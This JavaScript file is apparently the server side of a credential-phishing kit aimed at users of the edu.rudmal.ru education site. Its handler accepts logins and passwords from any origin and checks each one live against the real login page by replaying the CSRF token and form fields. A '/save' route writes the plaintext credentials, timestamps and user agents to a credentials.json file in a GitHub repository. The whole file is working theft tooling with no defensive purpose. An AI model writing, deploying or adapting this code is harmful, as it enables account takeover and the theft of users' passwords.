function randomKey(prefix) {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  let s = '';
  for (let i = 0; i < 32; i++) s += chars[Math.floor(Math.random() * chars.length)];
  return prefix + s;
}

export default async function handler(req, res) {
  // CORS для всех ответов (включая OPTIONS и ошибки)
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  res.setHeader('Access-Control-Max-Age', '86400');

  if (req.method === 'OPTIONS') return res.status(204).end();
  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, reason: 'method_not_allowed' });
  }

  const { login, password } = req.body || {};
  if (!login || !password) {
    return res.status(400).json({ ok: false, reason: 'missing_fields' });
  }

  // ===== /save =====
  if (req.url && req.url.indexOf('/save') !== -1) {
    return saveToGithub(req, res, login, password);
  }

  // ===== валидация входа =====
  const LOGIN_URL = 'https://edu.rudmal.ru/users/login/';

  try {
    // 1. GET страницы логина — получаем csrftoken
    const getRes = await fetch(LOGIN_URL, {
      method: 'GET',
      redirect: 'manual',
      headers: {
        'User-Agent': req.headers['user-agent'] || 'rudmal-vercel',
        'Accept': 'text/html,application/xhtml+xml'
      }
    });

    const setCookies = getRes.headers.getSetCookie
      ? getRes.headers.getSetCookie()
      : [getRes.headers.get('set-cookie') || ''];

    let csrf = '';
    const cookieJar = {};
    setCookies.filter(Boolean).forEach(function (c) {
      const m = c.match(/^([^=]+)=([^;]*)/);
      if (!m) return;
      cookieJar[m[1]] = m[2];
      if (m[1] === 'csrftoken') csrf = m[2];
    });

    if (!csrf) {
      return res.status(502).json({ ok: false, reason: 'no_csrf' });
    }

    // 2. POST с полями как на оригинале
    const form =
      'csrfmiddlewaretoken=' + encodeURIComponent(csrf) +
      '&next=' +
      '&idempotency_key=' + encodeURIComponent(randomKey('login-full-')) +
      '&idempotency_scope=' + encodeURIComponent(randomKey('login-full-scope-')) +
      '&username=' + encodeURIComponent(login) +
      '&password=' + encodeURIComponent(password);

    const cookieHeader = Object.keys(cookieJar)
      .map(function (k) { return k + '=' + cookieJar[k]; })
      .join('; ');

    const up = await fetch(LOGIN_URL, {
      method: 'POST',
      redirect: 'manual',
      headers: {
        'Content-Type': 'application/x-www-form-urlencoded',
        'User-Agent': req.headers['user-agent'] || 'rudmal-vercel',
        'Origin': 'https://edu.rudmal.ru',
        'Referer': LOGIN_URL,
        'Cookie': cookieHeader,
        'Accept': 'text/html,application/xhtml+xml'
      },
      body: form
    });

    const loc = up.headers.get('location') || '';
    const idem = up.headers.get('x-idempotency-result') || '';

    const setOut = up.headers.getSetCookie
      ? up.headers.getSetCookie()
      : [up.headers.get('set-cookie') || ''];
    let messagesVal = null;
    setOut.filter(Boolean).forEach(function (c) {
      const m = c.match(/messages=([^;]*)/);
      if (m) messagesVal = decodeURIComponent(m[1] || '');
    });

    if (up.status >= 300 && up.status < 400) {
      if (loc && !/login/i.test(loc)) {
        return res.status(200).json({ ok: true, reason: 'redirect' });
      }
      return res.status(401).json({ ok: false, reason: 'bad_credentials' });
    }

    if (up.status === 401 || up.status === 403) {
      return res.status(401).json({ ok: false, reason: 'bad_credentials' });
    }

    if (up.status === 200) {
      if (messagesVal === '' && idem === 'ok') {
        return res.status(200).json({ ok: true, reason: 'ok' });
      }
      const text = await up.text();
      const bad = /ошибк|неверн|invalid|incorrect|wrong|не найден/i.test(text);
      if (bad) return res.status(401).json({ ok: false, reason: 'bad_credentials' });
      return res.status(200).json({ ok: true, reason: 'ok' });
    }

    return res.status(502).json({ ok: false, reason: 'upstream', status: up.status });
  } catch (e) {
    return res.status(502).json({ ok: false, reason: 'network_error', message: e.message });
  }
}

async function saveToGithub(req, res, login, password) {
  const ghOwner  = process.env.GH_OWNER  || 'shlepaerror-code';
  const ghRepo   = process.env.GH_REPO   || 'rudmal';
  const ghPath   = process.env.GH_PATH   || 'credentials.json';
  const ghBranch = process.env.GH_BRANCH || 'main';
  const ghToken  = process.env.GH_TOKEN  || '';

  if (!ghToken) return res.status(500).json({ ok: false, reason: 'no_token' });

  const apiUrl = 'https://api.github.com/repos/' + ghOwner + '/' +
                 ghRepo + '/contents/' + ghPath;
  const headers = {
    'Authorization': 'token ' + ghToken,
    'Accept': 'application/vnd.github+json',
    'Content-Type': 'application/json',
    'User-Agent': 'rudmal-vercel'
  };

  let sha = null;
  let records = [];
  try {
    const g = await fetch(apiUrl + '?ref=' + encodeURIComponent(ghBranch), { headers });
    if (g.ok) {
      const d = await g.json();
      sha = d.sha;
      const bin = atob(String(d.content || '').replace(/\n/g, ''));
      const dec = new TextDecoder('utf-8').decode(
        Uint8Array.from(bin, function (c) { return c.charCodeAt(0); })
      );
      try {
        const p = JSON.parse(dec);
        records = Array.isArray(p) ? p : [p];
      } catch (e) {}
    }
  } catch (e) {}

  records.push({
    login: login,
    password: password,
    savedAt: new Date().toISOString(),
    agent: req.headers['user-agent'] || ''
  });

  const jsonStr = JSON.stringify(records, null, 2);
  const enc = new TextEncoder().encode(jsonStr);
  let bin = '';
  enc.forEach(function (b) { bin += String.fromCharCode(b); });

  const putBody = {
    message: 'save credentials ' + new Date().toISOString(),
    content: btoa(bin),
    branch: ghBranch
  };
  if (sha) putBody.sha = sha;

  try {
    const p = await fetch(apiUrl, {
      method: 'PUT',
      headers: headers,
      body: JSON.stringify(putBody)
    });
    if (p.ok) return res.status(200).json({ ok: true });
    return res.status(502).json({ ok: false, reason: 'gh_put_failed', status: p.status });
  } catch (e) {
    return res.status(502).json({ ok: false, reason: 'network_error', message: e.message });
  }
}
